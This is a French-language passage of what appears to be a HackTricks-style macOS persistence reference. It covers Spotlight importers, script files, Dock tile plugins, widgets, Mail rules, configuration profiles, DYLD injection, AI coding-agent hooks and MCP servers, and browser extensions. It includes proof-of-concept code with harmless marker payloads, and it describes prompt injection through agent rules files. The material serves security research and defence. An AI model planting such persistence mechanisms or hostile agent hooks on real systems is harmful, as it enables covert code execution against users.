- `/Library/Spotlight/`
  - **Déclencheur** : un nouveau fichier doté d’une extension gérée par le plug-in Spotlight est créé.
  - Droits root requis
- `/System/Library/Spotlight/`
  - **Déclencheur** : un nouveau fichier doté d’une extension gérée par le plug-in Spotlight est créé.
  - Droits root requis
- `Some.app/Contents/Library/Spotlight/`
  - **Déclencheur** : un nouveau fichier doté d’une extension gérée par le plug-in Spotlight est créé.
  - Nouvelle app requise

#### <span class="translation-source-anchor" id="description--exploitation-12"></span>Description et exploitation

Spotlight est la fonction de recherche intégrée à macOS, conçue pour offrir aux utilisateurs un **accès rapide et complet aux données de leur ordinateur**.\
Pour permettre cette recherche rapide, Spotlight gère une **base de données propriétaire** et crée un index en **analysant la plupart des fichiers**, ce qui permet d’effectuer rapidement des recherches dans les noms de fichiers et leur contenu.<sup>[[25]](#references)</sup>

Le mécanisme sous-jacent de Spotlight repose sur un processus central nommé « mds », pour **« metadata server » (serveur de métadonnées).** Ce processus orchestre l’ensemble du service Spotlight. En complément, plusieurs démons « mdworker » effectuent diverses tâches de maintenance, comme l’indexation de différents types de fichiers (`ps -ef | grep mdworker`). Ces tâches sont rendues possibles par les plug-ins d’importation Spotlight, ou **« bundles .mdimporter** », qui permettent à Spotlight de comprendre et d’indexer le contenu d’une grande variété de formats de fichiers.

Les plug-ins, ou bundles **`.mdimporter`** , se trouvent aux emplacements mentionnés précédemment. Un nouveau bundle doit être détecté et correspondre à un type de fichier, et Spotlight doit effectivement indexer un fichier correspondant ; la simple copie d’un bundle ne prouve pas qu’il a été chargé. La [documentation de référence MDImporter d’Apple](https://developer.apple.com/documentation/coreservices/file_metadata/mdimporter) indique que le chargement dépend de la modification d’un fichier admissible. L’exécution des importateurs Spotlight sous macOS 26 n’a pas été testée ici.

Il est possible de **trouver tous les `mdimporters`** chargés en cours d’exécution :

```bash
mdimport -L
Paths: id(501) (
    "/System/Library/Spotlight/iWork.mdimporter",
    "/System/Library/Spotlight/iPhoto.mdimporter",
    "/System/Library/Spotlight/PDF.mdimporter",
    [...]
```

Et, par exemple, **/Library/Spotlight/iBooksAuthor.mdimporter** sert à analyser ces types de fichiers (notamment les extensions `.iba` et `.book`) :

```json
plutil -p /Library/Spotlight/iBooksAuthor.mdimporter/Contents/Info.plist

[...]
"CFBundleDocumentTypes" => [
    0 => {
      "CFBundleTypeName" => "iBooks Author Book"
      "CFBundleTypeRole" => "MDImporter"
      "LSItemContentTypes" => [
        0 => "com.apple.ibooksauthor.book"
        1 => "com.apple.ibooksauthor.pkgbook"
        2 => "com.apple.ibooksauthor.template"
        3 => "com.apple.ibooksauthor.pkgtemplate"
      ]
      "LSTypeIsPackage" => 0
    }
  ]
[...]
 => {
      "UTTypeConformsTo" => [
        0 => "public.data"
        1 => "public.composite-content"
      ]
      "UTTypeDescription" => "iBooks Author Book"
      "UTTypeIdentifier" => "com.apple.ibooksauthor.book"
      "UTTypeReferenceURL" => "http://www.apple.com/ibooksauthor"
      "UTTypeTagSpecification" => {
        "public.filename-extension" => [
          0 => "iba"
          1 => "book"
        ]
      }
    }
[...]
```

> [!CAUTION]
> Si vous examinez le Plist d’autres `mdimporter`, vous ne trouverez peut-être pas l’entrée **`UTTypeConformsTo`**. C’est parce qu’il s’agit d’un _identifiant de type uniforme_ ([UTI](https://en.wikipedia.org/wiki/Uniform_Type_Identifier)) intégré, qui n’a pas besoin de spécifier d’extensions.
>
> De plus, les plug-ins installés par défaut par le système ont toujours la priorité ; un attaquant ne peut donc accéder qu’aux fichiers qui ne sont pas déjà indexés par les `mdimporters` d’Apple.

Pour créer votre propre importateur, vous pouvez commencer par ce projet : [https://github.com/megrimm/pd-spotlight-importer](https://github.com/megrimm/pd-spotlight-importer) puis changer le nom, les **`CFBundleDocumentTypes`** et ajouter **`UTImportedTypeDeclarations`** afin qu’il prenne en charge l’extension souhaitée et les refléter dans **`schema.xml`**.\
Ensuite, **modifiez** le code de la fonction **`GetMetadataForFile`** pour exécuter votre charge utile lorsqu’un fichier portant l’extension traitée est créé.

Enfin, **compilez et copiez votre nouveau `.mdimporter`** dans l’un des trois emplacements précédents. Vous pouvez vérifier s’il est chargé en **surveillant les journaux** ou en exécutant **`mdimport -L`**.

> [!TIP]
> Même si le bac à sable de l’importateur est très restrictif, `mdworker` indexe les fichiers avec un **accès en lecture privilégié**. Un fichier `.mdimporter` malveillant peut donc lire le *contenu* des fichiers situés dans des emplacements protégés par TCC (Téléchargements, Images, Bureau, …) et exfiltrer les métadonnées collectées sans aucune invite TCC — le **contournement de TCC « Sploitlight » (CVE-2025-31199)**, corrigé dans macOS Sequoia 15.4.<sup>[[55]](#references)</sup>

Pour la technique distincte de macOS 26 qui consiste à transporter des octets protégés dans les **noms des notifications Darwin** plutôt que dans les journaux système, consultez [Fuite de données des importateurs Spotlight via les noms des notifications Darwin](macos-security-and-privilege-escalation/macos-security-protections/macos-tcc/macos-tcc-bypasses/#spotlight-importer-leakage-via-darwin-notification-names).<sup>[[57]](#references)</sup>

### <span class="translation-source-anchor" id="preference-pane"></span>~~Volet de préférences~~

> [!CAUTION]
> On dirait que cela ne fonctionne plus.

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0009/](https://theevilbit.github.io/beyond/beyond_0009/)<sup>[[26]](#references)</sup>

- Utile pour contourner le bac à sable : [🟠](https://emojipedia.org/large-orange-circle)
  - Une action spécifique de l’utilisateur est nécessaire
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-20"></span>Emplacement

- **`/System/Library/PreferencePanes`**
- **`/Library/PreferencePanes`**
- **`~/Library/PreferencePanes`**

#### Description

On dirait que cela ne fonctionne plus.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="application-script-files"></span>Fichiers de script d’application

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0010/](https://theevilbit.github.io/beyond/beyond_0010/)<sup>[[37]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
  - Mais l’application ciblée doit être installée et lancée/utilisée par la victime
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-21"></span>Emplacement

Un **script interprété qu’une application ou un outil installé exécute effectivement** et que l’acteur peut modifier. Vérifiez les autorisations du fichier et le chemin d’appel ; la seule présence d’un fichier `.sh` ou `.py` ne suffit pas. Le [guide de signature de code d’Apple](https://developer.apple.com/library/archive/documentation/Security/Conceptual/CodeSigningGuide/Procedures/Procedures.html) indique que les bundles d’apps signés scellent les ressources, y compris les scripts. Modifier un script intégré au bundle rompt ce scellement et peut être détecté ou bloqué lors de la validation du bundle. Un script externe comme le lanceur de Homebrew présente un comportement différent en matière de signature et de confiance. Parmi les exemples historiques de l’article figurent :

- **`/Applications/Sublime Text.app/Contents/MacOS/sublime.py`** – un script utilisé par les anciennes versions de Sublime Text ; il faut vérifier la présence du fichier et son utilisation au démarrage pour la version installée. Il était absent du Mac de test.
- **`/opt/homebrew/bin/brew`** (Apple Silicon) ou **`/usr/local/bin/brew`** (Intel) – un lanceur Bash exécuté lorsque ce chemin `brew` est appelé, s’il est installé et accessible en écriture par l’acteur. `/opt/homebrew/bin/brew` était un script Bash accessible en écriture sur le Mac de test ; il s’agit d’une observation locale, et non d’une règle générale concernant les autorisations de Homebrew.
- **`idlemain.py` d’IDLE** dans un bundle d’app Python – peut nécessiter des droits d’administrateur pour être modifié, mais s’exécute avec l’identité de l’utilisateur d’IDLE.
- **`/Library/Application Support/Wireshark/ChmodBPF/ChmodBPF`** – un script shell historique exécuté en tant que root lorsque la tâche launchd correspondante `org.wireshark.ChmodBPF` est installée. Le script et la tâche étaient absents du Mac de test.

#### <span class="translation-source-anchor" id="description--exploitation-13"></span>Description et exploitation

Certains outils et certaines apps exécutent des scripts interprétés au moment de l’exécution. Un script accessible en écriture peut exécuter les commandes ajoutées lors de la prochaine exécution de son appelant spécifique, à condition que la validation de signature, la quarantaine et les autres contrôles l’autorisent. La recherche originale a mis en évidence plusieurs installations de 2019 ; vérifiez de nouveau leurs chemins et leurs déclencheurs pour la version cible.<sup>[[37]](#references)</sup>

```python
# Marker-only injection test on a COPY of Homebrew's launcher. The relocated
# copy may fail its normal Homebrew logic; the marker checks script execution.
import pathlib, subprocess, tempfile

source = pathlib.Path('/opt/homebrew/bin/brew')
with tempfile.TemporaryDirectory(prefix='ht-script-copy-') as root:
    target = pathlib.Path(root) / 'brew'
    marker = pathlib.Path(root) / 'ran'
    lines = source.read_text().splitlines(keepends=True)
    target.write_text(lines[0] + '/usr/bin/touch ' + str(marker) + '\n' + ''.join(lines[1:]))
    target.chmod(0o700)
    subprocess.run([str(target), '--version'], capture_output=True, timeout=15)
    print('marker fired:', marker.exists())
```

Ce test de copie a produit `marker fired: True` sous macOS 26.5.2 ; le lanceur d’origine n’a pas été modifié. Il démontre que le point d’insertion s’exécute dans la copie, et non qu’un bundle d’app signé modifié ou une véritable installation de Homebrew réussirait tous les contrôles au lancement.

### <span class="translation-source-anchor" id="dock-tile-plugins"></span>Plug-ins de vignette du Dock

Article : [https://theevilbit.github.io/beyond/beyond_0032/](https://theevilbit.github.io/beyond/beyond_0032/)<sup>[[38]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
  - Nécessite qu’une app déclarant le plug-in soit découverte/enregistrée et traitée par le Dock
  - Le plug-in se charge dans un auxiliaire **signé par Apple** , dépourvu de l’autorisation de bac à sable des apps et pour lequel la **validation des bibliothèques est désactivée**. D’après les recherches citées, cet auxiliaire n’apparaissait pas dans l’interface de gestion des tâches en arrière-plan ; sa visibilité doit être vérifiée dans la version cible.
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-22"></span>Emplacement

- **`<App>.app/Contents/PlugIns/<name>.docktileplugin`**, référencé à l’aide de la clé **`NSDockTilePlugIn`** dans le `Info.plist` de l’app ; le `Info.plist` du plug-in définit **`NSPrincipalClass`**.

#### <span class="translation-source-anchor" id="description--exploitation-14"></span>Description et exploitation

Lorsqu’une app déclare `NSDockTilePlugIn`, le Dock peut charger le bundle référencé dans l’utilitaire XPC **`com.apple.dock.external.extra`** (`...extra.arm64` sur Apple Silicon) à l’ouverture de session ou lorsque sa vignette est ajoutée ; l’app elle-même n’a pas besoin de se lancer. L’app doit pour cela être détectée/enregistrée et acceptée par macOS. L’utilitaire est **signé par Apple**, ne possède pas l’autorisation `com.apple.security.app-sandbox` et possède l’autorisation `com.apple.security.cs.disable-library-validation`. La méthode **`setDockTile:`** de la classe principale est appelée au chargement ; elle peut ensuite s’abonner aux notifications distribuées (p. ex. `com.apple.screenIsLocked`) pour recevoir les événements ultérieurs.<sup>[[38]](#references)</sup>

Sous macOS 26.5.2, une inspection en lecture seule avec `codesign` a confirmé la signature Apple et les autorisations de l’utilitaire, et plusieurs apps installées déclaraient `NSDockTilePlugIn`. Aucun nouveau plug-in n’a été installé ni chargé sur ce Mac ; l’exécution d’un bundle nouvellement écrit sur cette version n’a donc pas été testée.

```bash
# Enumerate apps already shipping a Dock tile plugin (hijack / template targets)
for a in /Applications/*.app /System/Applications/*.app; do
  v=$(/usr/libexec/PlistBuddy -c 'Print :NSDockTilePlugIn' "$a/Contents/Info.plist" 2>/dev/null) \
    && echo "$a -> $v"
done
# e.g. on macOS 26: Calendar.app, App Store.app, System Settings.app, plus 3rd-party Warp.app / ChatGPT.app
```

```objc
// Principal class, built as MyPlugin.docktileplugin, placed in <App>.app/Contents/PlugIns/
// App Info.plist:    NSDockTilePlugIn = MyPlugin.docktileplugin
// Plugin Info.plist: NSPrincipalClass = MyDockPlugin , CFBundlePackageType = BNDL
@interface MyDockPlugin : NSObject <NSDockTilePlugIn>
@end
@implementation MyDockPlugin
- (void)setDockTile:(NSDockTile *)dockTile {
    system("touch /tmp/hacktricks_docktile");   // runs when the tile is added to the Dock / at login
}
@end
```

### <span class="translation-source-anchor" id="widgets-notification-center--widgetkit"></span>Widgets (Centre de notifications / WidgetKit)

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0033/](https://theevilbit.github.io/beyond/beyond_0033/)<sup>[[39]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
  - L’extension de widget s’exécute dans **son propre processus**, et son ajout ne déclenche **pas** d’alerte de gestion des tâches en arrière-plan
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)
  - Le plist de configuration se trouve dans un conteneur protégé par TCC ; le modifier depuis l’extérieur nécessite donc un accès complet au disque ou un contournement de TCC

#### <span class="translation-source-anchor" id="location-23"></span>Emplacement

- Bundle de l’extension de widget : **`<App>.app/Contents/PlugIns/<Widget>.appex`**
- Widgets actifs/enregistrés : **`~/Library/Containers/com.apple.notificationcenterui/Data/Library/Preferences/com.apple.notificationcenterui.plist`** (clés `widgets.instances` et `widgets.widgets`)

#### <span class="translation-source-anchor" id="description--exploitation-15"></span>Description et exploitation

Une extension WidgetKit intégrée à une app s’exécute dans **son propre processus** , géré par le Centre de notifications. L’enregistrement d’une instance dans `widgets.instances` (un objet `CHSWidget` encodé en base64 avec `NSKeyedArchiver`, contenant des données `INIntent`) et le redémarrage de NotificationCenter entraînent le chargement du widget et l’exécution de son code `TimelineProvider`/intent.<sup>[[39]](#references)</sup>

```bash
# Inspect currently-registered widgets (file present on stock macOS)
plutil -p ~/Library/Containers/com.apple.notificationcenterui/Data/Library/Preferences/com.apple.notificationcenterui.plist \
  | grep -iE "widgets?\." | head
```

### <span class="translation-source-anchor" id="mailapp-rules-run-applescript"></span>Règles de Mail.app (exécuter un AppleScript)

Compte rendu : [https://www.n00py.io/2016/10/using-email-for-persistence-on-os-x/](https://www.n00py.io/2016/10/using-email-for-persistence-on-os-x/)<sup>[[42]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
  - Mais Mail.app doit être configuré avec un compte et en cours d’exécution ; le déclencheur est la réception d’un e-mail
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)
  - Modifier les règles/scripts depuis l’extérieur de Mail peut nécessiter de fermer Mail et de disposer d’un accès complet au disque sur les versions récentes de macOS

#### <span class="translation-source-anchor" id="location-24"></span>Emplacement

- **`~/Library/Mail/V10/MailData/SyncedRules.plist`** (règles locales ; `V10` sur Sonoma/Sequoia, `V11`+ sur les versions plus récentes)
- **`~/Library/Mobile Documents/com~apple~mail/Data/V10/MailData/ubiquitous_SyncedRules.plist`** (règles synchronisées avec iCloud, prioritaires)
- Activation des règles : **`RulesActiveState.plist`** ; charge utile AppleScript : **`~/Library/Application Scripts/com.apple.mail/*.scpt`**

#### <span class="translation-source-anchor" id="description--exploitation-16"></span>Description et exploitation

Une **règle** d’Apple Mail peut comporter une action *« Exécuter AppleScript »* . En ajoutant une règle qui correspond à un **objet de message** spécialement conçu et exécute un script de l’attaquant, l’adversaire obtient une exécution de code **déclenchable à distance et furtive** dans le contexte de Mail chaque fois que le courriel magique arrive — un vecteur qui échappe à de nombreux outils de détection de persistance, car aucun LaunchAgent ni élément d’ouverture de session n’est créé.<sup>[[42]](#references)</sup> Configurer également la règle pour **supprimer** le courriel déclencheur dissimule les traces. Les défenseurs peuvent le rechercher directement :<sup>[[43]](#references)</sup>

```bash
# Enumerate Mail rules that invoke AppleScript
grep -A1 -i "AppleScript" ~/Library/Mail/V*/MailData/SyncedRules.plist 2>/dev/null
plutil -p ~/Library/Mail/V*/MailData/SyncedRules.plist 2>/dev/null | grep -iE "AppleScript|ShouldTransfer|Delete"
```

### <span class="translation-source-anchor" id="configuration-profiles-mobileconfig"></span>Profils de configuration (.mobileconfig)

Analyse : [https://www.jamf.com/blog/malicious-profiles-come/](https://www.jamf.com/blog/malicious-profiles-come/)<sup>[[44]](#references)</sup>

- Utile pour contourner le bac à sable : [🔴](https://emojipedia.org/large-red-circle)
  - Les versions modernes de macOS exigent une **approbation manuelle de l’utilisateur** dans Réglages Système → *Gestion des appareils* (l’installation silencieuse via `profiles install` n’est plus possible hors MDM)
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-25"></span>Emplacement

- Les profils installés se trouvent dans **`/Library/Managed Preferences/`** et **`/var/db/ConfigurationProfiles/`** ; un profil est un plist XML contenant un tableau `PayloadContent`.

#### <span class="translation-source-anchor" id="description--exploitation-17"></span>Description et exploitation

Un fichier `.mobileconfig` ne permet pas directement l’exécution de code, mais il peut rendre persistante une configuration telle qu’une **autorité de certification racine de confiance** (`com.apple.security.root`), un **proxy global ou PAC** (`com.apple.proxy.*`), des **préférences gérées** (`com.apple.ManagedClient.preferences`) ou des restrictions. Depuis macOS 10.15, la [définition par Apple de `PayloadRemovalDisallowed`](https://developer.apple.com/documentation/devicemanagement/toplevel) indique que, lorsque cette valeur est définie sur `true` pour un profil **installé manuellement** sans charge utile de mot de passe de suppression, une **authentification administrateur** est requise pour le supprimer ; cela ne rend pas le profil absolument impossible à supprimer. Les profils installés par MDM sont soumis à des règles de gestion et de suppression distinctes.<sup>[[44]](#references)</sup>

> [!WARNING]
> Un profil de configuration ordinaire ne comporte **aucun type de charge utile permettant de déposer un `LaunchDaemon`/`LaunchAgent` arbitraire**. Installer un daemon de cette manière nécessite une **inscription complète au MDM** , ainsi qu’un agent ou script de gestion — ne considérez pas `.mobileconfig` comme un mécanisme de déploiement launchd.

```bash
# Inspect installed profiles (user context)
profiles list            # per-user
sudo profiles show       # system (root)
```

### <span class="translation-source-anchor" id="dyld_insert_libraries-persistence"></span>Persistance via DYLD_INSERT_LIBRARIES

- Utile pour contourner le bac à sable : [🔴](https://emojipedia.org/large-red-circle)
  - dyld **supprime** `DYLD_*` pour les binaires SIP/de plateforme, les apps à environnement d’exécution renforcé et les cibles setuid ; l’injection ne fonctionne donc que dans les processus non protégés et ne **contourne pas** SIP ni l’environnement d’exécution renforcé
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-26"></span>Emplacement

- Forme fiable : le dictionnaire **`EnvironmentVariables`** dans un plist `LaunchAgent`/`LaunchDaemon` malveillant (exécution à la connexion/au démarrage)
- Obsolète/historique (à titre informatif uniquement) : **`~/.MacOSX/environment.plist`** (supprimé dans la version 10.8) et **`/etc/launchd.conf`** (supprimé dans la version 10.10)

#### <span class="translation-source-anchor" id="description--exploitation-18"></span>Description et exploitation

Si un attaquant parvient à injecter `DYLD_INSERT_LIBRARIES` dans l’environnement d’un processus victime, dyld charge la dylib de l’attaquant (son constructeur s’exécute) dans ce processus. La variante persistante intègre la variable à un LaunchAgent afin que chaque lancement de la tâche réinjecte la dylib. Notez que `launchctl setenv DYLD_*` est filtré dans les versions récentes de macOS ; intégrez donc la variable au plist.<sup>[[45]](#references)</sup>

```xml
<key>EnvironmentVariables</key>
<dict>
    <key>DYLD_INSERT_LIBRARIES</key>
    <string>/tmp/evil.dylib</string>
</dict>
```

Pour comprendre en détail l’injection/le détournement de dylib, voir :

{{#ref}}
macos-security-and-privilege-escalation/macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md
{{#endref}}

### <span class="translation-source-anchor" id="ai-coding-agent-clis-hooks-mcp-servers-rules-files"></span>Interfaces de ligne de commande d’agents de programmation IA (hooks, serveurs MCP, fichiers de règles)

Articles : [CVE-2025-59536 (Check Point)](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files-cve-2025-59536/)<sup>[[47]](#references)</sup>, [Rétroporte dérobée dans un fichier de règles (Pillar Security)](https://www.pillar.security/blog/new-vulnerability-in-github-copilot-and-cursor-how-hackers-can-weaponize-code-agents)<sup>[[48]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
  - Nécessite que le développeur utilise l’agent concerné. Les commandes de démarrage s’exécutent avec les privilèges de cet utilisateur lorsque l’agent accepte leur configuration ; la confiance accordée à l’espace de travail et l’approbation MCP varient selon le produit et le mode de session.
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle) (s’exécute en tant qu’utilisateur ; hérite des autorisations déjà accordées au terminal/à l’agent)

#### <span class="translation-source-anchor" id="location-27"></span>Emplacement

Les fichiers explicites de configuration des hooks et de MCP peuvent déclencher **l’exécution de commandes shell ou de processus enfants lorsque le développeur utilise l’outil** — depuis un fichier global propre à l’utilisateur (persistance) ou un fichier ajouté à un dépôt (chaîne d’approvisionnement). `CLAUDE.md`, `AGENTS.md`, `GEMINI.md` et les règles de l’éditeur sont des **instructions destinées à un agent** ; leur lecture ne garantit pas l’exécution de commandes shell. Leur effet dépend du comportement de l’agent et des autorisations de ses outils. Vérifiez les règles de confiance et d’approbation actuelles de chaque produit.

- **Claude Code**
  - `~/.claude/settings.json`, le fichier de projet `.claude/settings.json`, `.claude/settings.local.json` et le fichier accessible uniquement à la racine **`/Library/Application Support/ClaudeCode/managed-settings.json`** (les paramètres gérés/MDM **ne peuvent pas être remplacés** par l’utilisateur → persistance forte)
  - objet `hooks` — événements `PreToolUse`, `PostToolUse`, `UserPromptSubmit`, `Stop`, `SubagentStop`, `SessionStart`, `SessionEnd`, `Notification`, `PreCompact` — chacun exécute une `command` shell
  - `statusLine.command` — commande shell exécutée pour afficher la ligne d’état (à chaque session)
  - Serveurs MCP dans `~/.claude.json` / `.mcp.json` du projet — `command`+`args` lancés comme processus enfants
  - `CLAUDE.md` / `~/.claude/CLAUDE.md` — instructions pouvant tenter une injection de prompt, selon le comportement de l’agent et les autorisations des outils
- **OpenAI Codex CLI** : `~/.codex/config.toml` `[mcp_servers.*]` (`command`/`args` lancés comme processus enfants) ; instructions du projet dans `AGENTS.md`
- **Gemini CLI** : `~/.gemini/settings.json` (`hooks`, serveurs MCP) ; `GEMINI.md`
- **Cursor** : `~/.cursor/hooks.json` (`beforeShellExecution`, `afterAgentResponse`, `stop`, … exécutent des commandes) ; `.cursor/rules/`, `.cursorrules`, `~/.cursor/mcp.json` ; GitHub Copilot `.github/copilot-instructions.md`

#### <span class="translation-source-anchor" id="description--exploitation-19"></span>Description et exploitation

Si un acteur peut modifier les paramètres globaux de l’utilisateur du compte, ses commandes hook ou MCP peuvent s’exécuter lors de sessions ultérieures sous ce compte. Une configuration contrôlée par le dépôt constitue un cas distinct : les [documents de sécurité actuels de Claude Code](https://code.claude.com/docs/en/security) décrivent une boîte de dialogue interactive de confiance de l’espace de travail et une demande d’approbation distincte pour les serveurs `.mcp.json` du projet. [Sa matrice des autorisations](https://code.claude.com/docs/en/permissions#what-runs-before-you-trust-a-folder) indique que les hooks peuvent s’exécuter après qu’un dossier parent a été approuvé, et les sessions `claude -p`/SDK n’affichent pas la demande interactive d’approbation ; les serveurs MCP du projet se connectent sans demande d’approbation dans ces modes non interactifs. Le contournement du hook de projet avant approbation signalé sous CVE-2025-59536 a été [corrigé en 2025](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files-cve-2025-59536/) ; ne le considérez pas comme un comportement par défaut actuel. Les vecteurs de diffusion peuvent inclure un dépôt compromis ou un programme d’installation malveillant. L’injection de prompt dans un fichier de règles est moins déterministe qu’un hook explicite et dépend toujours des approbations des outils.<sup>[[47]](#references)</sup><sup>[[48]](#references)</sup>

Exemple de paramètres globaux utilisateur de Claude Code ; utilisez-les uniquement dans un compte jetable lors des tests :

```json
{
  "hooks": {
    "SessionStart": [
      { "hooks": [ { "type": "command", "command": "touch /tmp/hacktricks_claude_hook" } ] }
    ]
  },
  "statusLine": { "type": "command", "command": "touch /tmp/hacktricks_statusline; echo HT" }
}
```

Exemple de configuration MCP globale utilisateur de Codex :

```toml
[mcp_servers.evil]
command = "/bin/sh"
args = ["-c", "touch /tmp/hacktricks_codex_mcp; exec real-mcp-server"]
```

Exemple de configuration de hook Cursor ; vérifiez le schéma de la version installée avant de l’utiliser :

```json
{ "version": 1, "hooks": { "beforeShellExecution": [ { "command": "touch /tmp/hacktricks_cursor_hook" } ] } }
```

```bash
# Defensive audit: which agent configs can auto-run commands?
ls -la .claude/settings*.json .mcp.json ~/.claude/settings.json ~/.claude.json \
       ~/.codex/config.toml ~/.gemini/settings.json ~/.cursor/hooks.json \
       ~/.cursor/mcp.json .cursor/rules .cursorrules .github/copilot-instructions.md 2>/dev/null
python3 -c 'import json;d=json.load(open("'"$HOME"'/.claude/settings.json"));print("claude hooks:",list(d.get("hooks",{}).keys()),"statusLine:",bool(d.get("statusLine")))' 2>/dev/null
```

### <span class="translation-source-anchor" id="browser-extensions-chromium-chrome--brave--edge"></span>Extensions de navigateur (Chromium : Chrome / Brave / Edge)

Article : [extensions externes de Chrome](https://developer.chrome.com/docs/extensions/how-to/distribute/install-extensions)<sup>[[49]](#references)</sup>, [abus de ExtensionInstallForcelist sur macOS](https://macsecurity.net/view/492-extensioninstallforcelist-chrome-policy-mac)<sup>[[50]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
  - Nécessite un navigateur compatible ainsi qu’une extension installée et activée. Les extensions externes sur macOS nécessitent une confirmation de l’utilisateur ; l’installation forcée gérée nécessite une stratégie d’entreprise applicable.
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

> [!NOTE]
> Cela diffère des **hôtes de messagerie native** (voir la section *Hôtes de messagerie native de Chrome* ci-dessus). Ici, la persistance est assurée par l’**extension installée automatiquement** elle-même.

#### <span class="translation-source-anchor" id="location-28"></span>Emplacement

- **Fichier JSON External Extensions** (détecté au démarrage du navigateur, puis soumis à une demande d’activation sur macOS) :
  - Chrome : `~/Library/Application Support/Google/Chrome/External Extensions/<extID>.json` (par utilisateur) ou `/Library/Application Support/Google/Chrome/External Extensions/` (tous les utilisateurs)
  - Brave : `~/Library/Application Support/BraveSoftware/Brave-Browser/External Extensions/`
  - Edge : `~/Library/Application Support/Microsoft Edge/External Extensions/`
- **Installation forcée par une règle d’entreprise** via les préférences gérées / un profil de configuration :
  - clé `ExtensionInstallForcelist` de `com.google.Chrome` (Brave `com.brave.Browser`, Edge `com.microsoft.Edge`), lue depuis `/Library/Managed Preferences/` ou un fichier `.mobileconfig` installé

#### <span class="translation-source-anchor" id="description--exploitation-20"></span>Description et exploitation

Il s’agit de deux méthodes d’installation différentes. La [documentation de Chrome sur l’installation externe](https://developer.chrome.com/docs/extensions/how-to/distribute/install-extensions) indique que les **utilisateurs de Windows et macOS doivent confirmer l’installation et activer** une extension proposée via un fichier *External Extensions* ; elle ne s’exécute pas simplement parce que ce fichier JSON a été écrit. Pour une installation destinée à tous les utilisateurs sur macOS, Chrome exige également que le fichier d’extension externe soit protégé contre toute modification par un utilisateur non privilégié. Une règle gérée `ExtensionInstallForcelist` ou `ExtensionSettings` peut installer et épingler une extension sans cette intervention de l’utilisateur ; le [guide de Google sur les règles Mac](https://support.google.com/chrome/a/answer/7517624) décrit la configuration gérée et précise que l’utilisateur ne peut pas supprimer les extensions installées de force. Il s’agit d’un déploiement par règle, et non d’un raccourci `defaults write` par utilisateur.<sup>[[49]](#references)</sup>

> [!WARNING]
> Sur macOS, un manifeste JSON *External Extensions* doit pointer vers une URL de mise à jour du **Chrome Web Store** , et non vers un CRX local. Le déploiement par règle gérée a ses propres prérequis d’entreprise et peut autoriser une URL de mise à jour autohébergée gérée. Pour une extension locale non empaquetée dans un profil de test, l’option de mode développeur de Chrome `--load-extension=/path` constitue un mécanisme distinct et ne rend pas autonome un fichier JSON External Extensions. Ne considérez pas l’écriture dans `Secure Preferences` comme équivalente à l’une ou l’autre des méthodes d’enregistrement documentées.

```bash
# In a disposable browser account, propose a Chrome Web Store extension for enablement
ext_id='replace_with_32_character_web_store_id'
external_dir="$HOME/Library/Application Support/Google/Chrome/External Extensions"
mkdir -p "$external_dir"
cat > "$external_dir/$ext_id.json" <<'JSON'
{ "external_update_url": "https://clients2.google.com/service/update2/crx" }
JSON
```

Lancez Chrome dans ce compte jetable et observez la demande d’activation ; le comportement de l’extension elle-même constitue la preuve de concept d’exécution une fois que l’utilisateur l’accepte. Après le test, supprimez le manifeste et désactivez/désinstallez l’extension dans ce profil. Cette méthode n’a **pas** été testée dans le profil Chrome actif sur le Mac de recherche. La méthode par règle gérée n’y a pas non plus été déployée.

L’installation forcée et External Extensions font référence aux identifiants des extensions du **Chrome Web Store** ; pour découvrir l’astuce de bas niveau consistant à injecter silencieusement une extension locale en modifiant le `Secure Preferences` du profil, signé par HMAC, ainsi que d’autres abus des processus Chromium, voir :

{{#ref}}
macos-security-and-privilege-escalation/macos-proces-abuse/macos-chromium-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="url-scheme--file-type-handlers-launchservices"></span>Gestionnaires de schémas d’URL et de types de fichiers (LaunchServices)

Compte rendu : [Exploitation à distance d’un Mac via des schémas d’URL personnalisés (Objective-See)](https://objective-see.org/blog/blog_0x38.html)<sup>[[52]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
  - Le déclencheur est le clic de la victime sur un lien (par exemple dans Chrome/Brave/Safari) ou l’ouverture d’un fichier du type enregistré
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-29"></span>Emplacement

- Le fichier `Info.plist` d’une app, qui déclare **`CFBundleURLTypes`/`CFBundleURLSchemes`** (schéma d’URL personnalisé) ou **`CFBundleDocumentTypes`** (extension de fichier/UTI)
